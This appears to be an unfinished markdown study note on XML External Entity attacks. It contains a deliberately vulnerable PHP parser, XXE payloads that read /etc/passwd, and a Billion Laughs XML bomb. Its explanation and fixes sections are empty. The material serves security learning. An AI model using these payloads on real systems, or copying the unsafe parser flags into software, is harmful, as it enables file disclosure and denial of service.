> An XML External Entity attack is a type of attack against an application that parses XML input. This attack occurs when XML input containing a reference to an external entity is processed by a weakly configured XML parser.
___

## Index

- [Explanation](#explanation)
- [Risk Matrix](#risk-matrix)
- [Exploitations](#exploitations)
    - [Code Snippets](#code-snippets-E)
- [Fixes](#fixes)
    - [Code Snippets](#code-snippets-F)
- [Resources Over Web](#resources)
- [To do list](#to-do)

___

## Explanation<a name="explanation"></a>



---

## Risk Matrix<a name="risk-matrix"></a>

- XML external entity (XXE) injection is a severe vulnerability, so depending on the possible impact it can be considered as High risk or even Critical (especially if OS command execution can be achieved).

---

## Exploitations<a name="exploitations"></a>

- An attacker can escalate an XXE attack to compromise the underlying server or other back-end infrastructure, by leveraging the XXE vulnerability to perform 
  - Server-side request forgery (SSRF) attacks.
  - Remote code execution (RCE)
  - Denial of service (DoS)

### Code Snippets<a name="code-snippets"></a>

#### Example-1 XXE - Injection, External Entities 

```php
<?php     
libxml_disable_entity_loader (false);
$xmlfile = file_get_contents('php://input');
$dom = new DOMDocument();
$dom->loadXML($xmlfile, LIBXML_NOENT | LIBXML_DTDLOAD);
$creds = simplexml_import_dom($dom);
$user = $creds->user;
$pass = $creds->pass;
echo "You have logged in as user $user";
```

#### Example-1A: This code will introduce vulnerability as 

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [ <!ELEMENT foo ANY >
<!ENTITY xxe SYSTEM "file:///etc/passwd" >]>
<creds>
    <user>&xxe;</user>
    <pass>mypass</pass>
</creds>
```

#### Example-1B: As keyword `SYSTEM`, `PUBLIC` also allows to read the files

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [ <!ELEMENT foo ANY >
<!ENTITY xxe PUBLIC 'text' "file:///etc/passwd" >]>
<creds>
    <user>&xxe;</user>
    <pass>mypass</pass>
</creds>
```

#### Example-2: Billion Laughs/XML Bomb - Denial Of Service

```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
<!ENTITY lol "lol">
<!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
<!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
<!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
<!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
<!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">
<!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;">
<!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;">
<!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">
]>
<lolz>&lol9;</lolz>
```

---

## Fixes<a name="fixes"></a>



### Code Snippets<a name="code-snippets-F"></a>


---
## Resources Over Web<a name="resources"></a>



---

## To do list<a name="to-do"></a>

TBD
